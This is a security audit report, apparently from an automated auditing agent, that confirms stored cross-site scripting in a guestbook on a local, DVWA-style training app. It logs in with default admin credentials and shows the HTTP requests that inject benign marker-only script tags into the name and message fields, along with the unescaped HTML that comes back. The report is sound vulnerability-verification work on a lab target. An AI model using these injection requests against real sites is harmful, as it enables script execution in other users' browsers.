# H7 Independent Audit — Stored XSS (guestbook)

**Hypothesis:** Guestbook message/name fields at `vulnerabilities/xss_s/` are stored and rendered without HTML sanitization, enabling stored XSS.  
**Class:** xss-stored  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Target:** http://localhost:4280  
**Security level:** low  
**Auth:** admin / password (PHPSESSID session + `security=low`)

## Reproduction (independent)

### 1. Session setup
- GET `/login.php`, extract `user_token`
- POST login with `username=admin&password=password&Login=Login&user_token=...`
- Confirmed logged in as admin; security level low

### 2. Message-field stored XSS (unique marker)

**Marker:** `AUDITH7_1785688470_r7x` (generated at audit time; not taken from prior evidence)

**Request:**
```http
POST /vulnerabilities/xss_s/ HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=...; security=low
Content-Type: application/x-www-form-urlencoded

txtName=H7audit&mtxMessage=<script>/*AUDITH7_1785688470_r7x*/</script>&btnSign=Sign+Guestbook
```

**Observed on POST response and subsequent GET** of `/vulnerabilities/xss_s/`:
```html
<div id="guestbook_comments">Name: H7audit<br />Message: <script>/*AUDITH7_1785688470_r7x*/</script><br /></div>
```

- Payload persisted across a fresh GET (stored, not only reflected on the POST response).
- Raw `<script>` tag is present in HTML; marker is not HTML-entity-encoded (`&lt;script&gt;` absent).
- A browser loading the guestbook would parse and execute the script element.

### 3. Name-field stored XSS (second unique marker)

**Marker:** `N7_88478`

**Request:**
```http
POST /vulnerabilities/xss_s/
txtName=<script>/*N7_88478*/</script>&mtxMessage=namefieldprobe&btnSign=Sign+Guestbook
```

**Observed on subsequent GET:**
```html
<div id="guestbook_comments">Name: <script>/*N7_88478*/</script><br />Message: namefieldprobe<br /></div>
```

Same conclusion: name is stored and re-rendered without sanitization.

## Success criteria
| Criterion | Result |
|-----------|--------|
| Unique marker submitted by auditor only | Yes |
| Marker appears in page HTML after POST | Yes |
| Marker still present on independent GET (persistence) | Yes |
| Payload rendered as live HTML/script, not escaped | Yes |
| Both name and message implicated as claimed | Yes |

## Verdict
**audited-confirmed** — Stored XSS independently reproduced on both guestbook fields at `vulnerabilities/xss_s/` under security=low.
